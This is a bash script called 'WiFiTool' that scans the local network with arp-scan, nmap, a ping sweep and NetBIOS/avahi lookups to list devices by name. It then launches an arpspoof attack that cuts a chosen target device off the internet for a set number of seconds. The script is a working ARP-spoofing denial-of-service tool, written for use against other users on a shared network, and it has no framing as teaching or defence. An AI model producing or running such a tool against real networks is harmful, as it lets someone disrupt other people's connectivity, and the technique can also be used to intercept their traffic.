#!/bin/bash

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m'

echo -e "${RED}=====================================${NC}"
echo -e "${GREEN}   WiFiTool v4.0 - DEVICE NAMES${NC}"
echo -e "${RED}=====================================${NC}"

# WiFi Interface check
INTERFACE=$(ip route | grep default | awk '{print $5}' | head -n 1)
echo -e "${YELLOW}[1/7] Detected interface:${NC} $INTERFACE"
read -p "Is it good interface? (t/n): " choice
if [[ "$choice" != "t" ]]; then
    read -p "Input interface name (e.g., wlp2s0): " INTERFACE
fi

# Information about NETWORK
GATEWAY=$(ip route | grep default | awk '{print $3}' | head -n 1)
echo -e "${YELLOW}[2/7] Detected gateway (route):${NC} $GATEWAY"
NETWORK=$(echo $GATEWAY | cut -d. -f1-3)
echo -e "${YELLOW}[3/7] IP range:${NC} $NETWORK.0/24"

# Scan using multiple methods
echo -e "${YELLOW}[4/7] Full network scan (time: ~2m)...${NC}"

TMP_FILE=$(mktemp)
TMP_NAMES=$(mktemp)

# Method 1: arp-scan
echo -e "${BLUE}   [1/4] arp-scan (Timeout: 10s)...${NC}"
sudo arp-scan --localnet --timeout=10000 --retry=3 2>/dev/null | grep -E "([0-9]{1,3}\.){3}[0-9]{1,3}" | grep -v $GATEWAY | grep -v $(hostname -I | awk '{print $1}') | awk '{print $1}' >> $TMP_FILE

# Method 2: nmap
echo -e "${BLUE}   [2/4] nmap - scan with hostnames...${NC}"
sudo nmap -sn -R -PR $NETWORK.0/24 2>/dev/null | grep -E "([0-9]{1,3}\.){3}[0-9]{1,3}" | grep -v $GATEWAY | grep -v $(hostname -I | awk '{print $1}') | awk '{print $5}' >> $TMP_FILE

# Method 3: ping sweep
echo -e "${BLUE}   [3/4] Ping entire network (254 addresses)...${NC}"
for i in {1..254}; do
    ping -c 1 -W 1 $NETWORK.$i 2>/dev/null | grep "64 bytes" | cut -d' ' -f4 | cut -d':' -f1 >> $TMP_FILE &
    if [ $((i % 10)) -eq 0 ]; then
        echo -ne "\r      Progress: $i/254...   "
    fi
done
wait
echo -e "\r      Progress: 254/254 - Done!      "

# Method 4: ARP + names NetBIOS/avahi
echo -e "${BLUE}   [4/4] Checking ARP table...${NC}"
arp -n | grep -E "([0-9]{1,3}\.){3}[0-9]{1,3}" | grep -v $GATEWAY | grep -v $(hostname -I | awk '{print $1}') | awk '{print $1}' >> $TMP_FILE

# Sort and delete duplicates
sort -u $TMP_FILE -o $TMP_FILE

# Retrieving device names
echo -e "\n${YELLOW}[5/7] Fetching device names (reverse DNS, NetBIOS)...${NC}"

> $TMP_NAMES

while read IP; do
    HOSTNAME=$(sudo nmap -sn -R $IP 2>/dev/null | grep -E "Nmap scan report for" | head -n1 | cut -d' ' -f5- | sed 's/([0-9.]*)//g' | sed 's/ //g')
    
    if [ -z "$HOSTNAME" ]; then
        HOSTNAME=$(avahi-resolve -a $IP 2>/dev/null | awk '{print $2}')
    fi
    
    if [ -z "$HOSTNAME" ]; then
        HOSTNAME=$(nbtscan $IP 2>/dev/null | grep -E "([0-9]{1,3}\.){3}[0-9]{1,3}" | awk '{print $2}')
    fi
    
    if [ -z "$HOSTNAME" ]; then
        HOSTNAME="Unkown"
    fi
    
    # Save to file
    echo "$IP $HOSTNAME" >> $TMP_NAMES
done < $TMP_FILE


# Results
echo -e "\n${GREEN}=========================================${NC}"
echo -e "${GREEN}   FOUND DEVICES (IP + NAME):${NC}"
echo -e "${GREEN}=========================================${NC}"

if [ -s $TMP_NAMES ]; then
    cat -n $TMP_NAMES | while read NUM IP NAME; do
        echo -e "${CYAN}$NUM.${NC} ${GREEN}$IP${NC} → ${YELLOW}$NAME${NC}"
    done
    
    TOTAL=$(cat $TMP_NAMES | wc -l)
    echo -e "\n${GREEN}Found: $TOTAL devices${NC}"
else
    echo -e "${RED}No devices found!${NC}"
    rm -f $TMP_FILE $TMP_NAMES
    exit 1
fi

echo -e "${GREEN}=========================================${NC}"

# Set target
echo ""
read -p "Input target IP (e.g. 192.168.0.105): " TARGET_IP

# Set time
read -p "Kick duration? (e.g. 30): " TIME

# Y/N 
echo -e "${RED}=====================================${NC}"
echo -e "${GREEN}Ready!${NC}"
echo "Interface: $INTERFACE"
echo "Gateway: $GATEWAY"
echo "Target: $TARGET_IP"
echo "Time: $TIME s"
echo -e "${RED}=====================================${NC}"
read -p "Press ENTER to start..."

# attack
echo -e "${GREEN}[6/7] kick $TARGET_IP for $TIME seconds...${NC}"

sudo arpspoof -i $INTERFACE -t $TARGET_IP $GATEWAY > /dev/null 2>&1 &
ARPSPOOF_PID=$!

for ((i=$TIME; i>0; i--)); do
    echo -ne "\rRemaining: $i seconds...   "
    sleep 1
done

# finish
echo -e "\n${RED}[7/7] Time's up! Stopping the attack.${NC}"
sudo kill $ARPSPOOF_PID 2>/dev/null
sudo arp -d $TARGET_IP 2>/dev/null

rm -f $TMP_FILE $TMP_NAMES

echo -e "${GREEN} Done! The target should have internet access now.${NC}"
